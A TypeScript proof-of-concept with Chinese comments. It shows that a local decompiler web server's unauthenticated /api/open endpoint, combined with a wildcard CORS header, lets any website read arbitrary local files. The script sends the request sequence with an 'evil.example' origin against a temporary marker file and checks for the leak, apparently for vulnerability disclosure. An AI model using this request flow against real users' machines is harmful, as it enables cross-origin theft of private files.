// PoC #1 (未鉴权 + 全量 CORS * → 任意本地文件跨域读取)
// 启动真实 Web 服务，模拟恶意站点从浏览器发起的请求流程（预检→open→resource）。
// 运行: npx tsx poc/poc-3-cors-fileread.ts
import { startWebServer } from '../src/web/server.ts';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { writeFileSync, rmSync } from 'node:fs';

async function main() {
  const secret = 'JDEC-POC-SECRET-' + Date.now();
  const marker = join(tmpdir(), 'jdec-poc-secret.txt');
  writeFileSync(marker, secret);

  const server = startWebServer(0, '127.0.0.1');
  await new Promise<void>((r) => server.once('listening', () => r()));
  const addr = server.address();
  const port = typeof addr === 'object' && addr ? addr.port : 0;
  const base = `http://127.0.0.1:${port}`;

  try {
    // 步骤 1: 浏览器跨域预检
    const pre = await fetch(base + '/api/open', {
      method: 'OPTIONS',
      headers: {
        origin: 'https://evil.example',
        'access-control-request-method': 'POST',
        'access-control-request-headers': 'content-type',
      },
    });
    console.log('OPTIONS ACAO:', pre.headers.get('access-control-allow-origin'));

    // 步骤 2: 无鉴权任意本地路径读取
    const r = await fetch(base + '/api/open', {
      method: 'POST',
      headers: { 'content-type': 'application/json', origin: 'https://evil.example' },
      body: JSON.stringify({ path: marker }),
    });
    const j = await r.json();
    console.log('POST /api/open status:', r.status, 'ACAO:', r.headers.get('access-control-allow-origin'));
    if (!j.jar_id) { console.log('open failed:', JSON.stringify(j)); return; }

    // 步骤 3: 把文件内容读回
    const rr = await fetch(`${base}/api/sessions/${j.jar_id}/resource?path=${encodeURIComponent(j.filename)}`);
    const res = await rr.json();
    console.log('GET /resource kind:', res.kind, 'content:', JSON.stringify(res.content));

    const acaoAllows = r.headers.get('access-control-allow-origin') === '*';
    const leak = res.content === secret;
    console.log('\n--- 任意本地文件跨域读取 ---');
    console.log('服务器对所有响应返回 ACAO:* ?', acaoAllows ? 'YES' : 'no');
    console.log('任意路径文件被读取并回传内容?', leak ? 'CONFIRMED (arbitrary local file read, cross-origin readable)' : 'no');
  } finally {
    rmSync(marker, { force: true });
    server.close();
  }
}

main().catch((e) => {
  console.error('FATAL', e);
  process.exit(1);
});
